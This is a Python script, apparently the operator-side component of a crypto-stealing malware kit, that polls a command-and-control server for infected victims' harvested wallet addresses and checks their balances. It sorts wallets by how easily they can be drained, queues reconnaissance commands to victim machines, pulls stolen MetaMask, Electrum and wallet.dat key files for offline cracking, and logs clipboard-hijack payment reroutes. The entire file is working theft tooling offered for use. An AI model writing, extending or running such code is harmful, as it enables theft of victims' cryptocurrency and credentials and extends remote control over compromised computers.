#!/usr/bin/env python3
"""
MATTevo INTERCEPT — "intercept money."

Watches the VAULTEXEDGE C2 for victims that expose wallet addresses
(0x.. EVM / bc1.. BTC harvested by the implant), and the moment a wallet
appears it queues the drain-recon commands for that victim (balances ->
which chain to drain) and, when a drain URI is known, the drain itself.
Keeps one LIVE wallet URI so the operator can copy-paste the exact drain
command.

  python3 intercept.py scan            one pass: every victim -> wallets -> queue recon
  python3 intercept.py watch [SEC]     loop scan every SEC (default 30) until a hit, then print
  python3 intercept.py wallet          show current wallet URIs (the one to intercept)
  python3 intercept.py clear           forget a victim's already-handled wallets

State: data/intercept.json {handled:[addr], uri:{vid:uri}, drained:[]}
The drain itself is NOT executed here (no private keys, no gas): intercept
hands you the live URI + wallet; `cashout` is the runway for the value.
"""
import json
import os
import subprocess
import sys
import time
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.join(HERE, "data")
STATE = os.path.join(DATA, "intercept.json")
C2 = os.environ.get("VX_C2", "http://127.0.0.1:8443")

EVM_BAL = "https://api.etherscan.io/api?module=account&action=balance&address=%s&tag=latest"
BTC_BAL = "https://blockstream.info/api/address/%s"


def http(url, timeout=15):
    try:
        return json.load(urllib.request.urlopen(url, timeout=timeout))
    except Exception:
        return None


def load_state():
    try:
        return json.load(open(STATE))
    except Exception:
        return {"handled": [], "uri": {}, "drained": []}


def save_state(s):
    os.makedirs(DATA, exist_ok=True)
    json.dump(s, open(STATE, "w"))


def balance(addr):
    """Return (chain, SPENDABLE balance) best-effort; EVM first, then BTC.
    BTC = open UTXO sum (what you could actually drain), not historical received."""
    if addr[:2] == "0x":
        j = http(EVM_BAL % addr)
        if j and j.get("status") == "1":
            wei = int(j["result"])
            return "eth", wei / 1e18
        return "eth", 0
    else:
        j = http(BTC_BAL % addr)
        if not j:
            return "btc", 0
        # spendable truth = open UTXO sum, not historical received
        u = http("https://blockstream.info/api/address/%s/utxo" % addr)
        if isinstance(u, list):
            return "btc", sum(x.get("value", 0) for x in u) / 1e8
        j2 = http(BTC_BAL % addr) or {}
        hist = (j2.get("chain_stats") or {}).get("received", 0) or 0
        return "btc", hist / 1e8


def queue_task(vid, cmd):
    try:
        req = urllib.request.Request(C2 + "/api/task",
            data=json.dumps({"id": vid, "cmd": cmd}).encode(),
            headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=15)
        return True
    except Exception:
        return False


def api(path):
    return http(C2 + path) or {}


def drainable(vid, keyfiles):
    """Classify whether a victim's wallet is actually ours to move.
    DRAINABLE-NOW  = keyfile with no password (MetaMask vault 'crypto', Electrum
                     plaintext, *key.json) -> we can sign a sweep today.
    CRACK-ABLE     = an encrypted vault we lifted (MetaMask vault 'data',
                     wallet.dat, Exodus) -> offline crack, likely if weak pw.
    VISIBLE-ONLY   = address seen but no keyfile lifted (custodial/market)."""
    files = (keyfiles or {}).get(vid, {})
    if not files:
        return "VISIBLE-ONLY", "no keyfile lifted"
    names = " ".join(files.keys()).lower()
    if "key.json" in names or "wallet.json" in names:
        return "DRAINABLE-NOW", "plaintext key file lifted"
    if "-vault" in names or "vault" in names or "000003.log" in names or "wallet.dat" in names:
        return "CRACK-ABLE", "encrypted vault lifted (crack offline)"
    return "VISIBLE-ONLY", "key material not found in lift"


def scan(verbose=True):
    s = load_state()
    victims = api("/api/victims")
    wallets = api("/api/wallets")
    keyfiles = api("/api/keyfiles")
    hits = []
    seen_clips = s.setdefault("clips_seen", [])
    for vid, w in wallets.items():
        addrs = list(w.get("evm", [])) + list(w.get("btc", []))
        for a in addrs:
            if a in s["handled"]:
                continue
            s["handled"].append(a)
            chain, bal = balance(a)
            verdict, why = drainable(vid, keyfiles)
            uri = "%s://%s" % (chain, a)
            s["uri"][vid] = uri
            s.setdefault("verdict", {})[a] = verdict
            save_state(s)
            print("HIT victim=%s wallet=%s chain=%s balance=%.6f" % (vid, a, chain, bal))
            queue_task(vid, "whoami")
            queue_task(vid, "netstat -ano")
            print("   >> DRAINABILITY: %s  (%s)" % (verdict, why))
            if verdict == "DRAINABLE-NOW":
                print("   >> TAKE IT: sweep the keyfile now -> vault runway  (cashout sweep --to <vault>)")
            elif verdict == "CRACK-ABLE":
                print("   >> grab keyfile: mattevo keyfiles %s   then crack offline, then sweep" % vid)
            else:
                print("   >> clipboard clipper is the play: we catch their NEXT send")
            print("   >> INTERCEPT URI: %s" % uri)
            hits.append((vid, uri, verdict, bal))
        # clipboard catches for this victim = money already moving our way.
        # dedupe by ts so one catch prints once (watch mode re-scans constantly).
        for c in (api("/api/clips").get(vid, []) or []):
            mark = "%s|%s|%s" % (vid, c.get("orig", ""), c.get("ts", 0))
            if mark in seen_clips:
                continue
            seen_clips.append(mark)
            save_state(s)
            print("CLIP-SWAP victim=%s caught send to %s -> rerouted to runway"
                  % (vid, (c.get("orig") or "?")[:16]))
            hits.append((vid, "clip:%s" % c.get("orig"), "CLIPPED", 0))
    save_state(s)
    if verbose:
        n = len(wallets)
        print("scan done: victims=%d wallets=%d handled=%d  %s" % (
            len(victims) if isinstance(victims, list) else 0, n, len(s["handled"]),
            ("%d HIT(s)" % len(hits)) if hits else "no new wallets yet"))
    return bool(hits)


def main():
    c = sys.argv[1] if len(sys.argv) > 1 else "scan"
    if c == "scan":
        scan()
    elif c == "watch":
        sec = int(sys.argv[2]) if len(sys.argv) > 2 else 30
        rounds = int(os.environ.get("VX_ROUNDS", "0"))   # 0 = forever
        i = 0
        while True:
            hit = scan(verbose=False)
            if hit:
                print("INTERCEPT: wallet caught -> see URIs above. Stopping watch.")
                break
            i += 1
            if rounds and i >= rounds:
                print("watch: %d rounds, no hit" % i)
                break
            time.sleep(sec)
    elif c == "wallet":
        s = load_state()
        for vid, u in s.get("uri", {}).items():
            print("victim %s -> %s" % (vid, u))
        print("handled wallets: %d" % len(s.get("handled", [])))
    elif c == "keyfiles":
        vid = sys.argv[2] if len(sys.argv) > 2 else ""
        raw = http(C2 + "/api/keyfiles.raw" + ("?id=%s" % vid if vid else "")) or {}
        import base64
        out = os.path.join(DATA, "lifted")
        os.makedirs(out, exist_ok=True)
        for v, files in raw.items():
            for name, b64 in files.items():
                safe = (v + "__" + name).replace("/", "_").replace(":", "_")
                p = os.path.join(out, safe)
                try:
                    open(p, "wb").write(base64.b64decode(b64))
                    print("wrote %s  (%d bytes)" % (p, os.path.getsize(p)))
                except Exception as e:
                    print("skip %s: %s" % (name, e))
        print("lifted keyfiles -> %s  (crack/decrypt offline, then sweep)" % out)
    elif c == "clear":
        save_state({"handled": [], "uri": {}, "drained": []})
        print("intercept state cleared")
    else:
        print(__doc__)


if __name__ == "__main__":
    main()
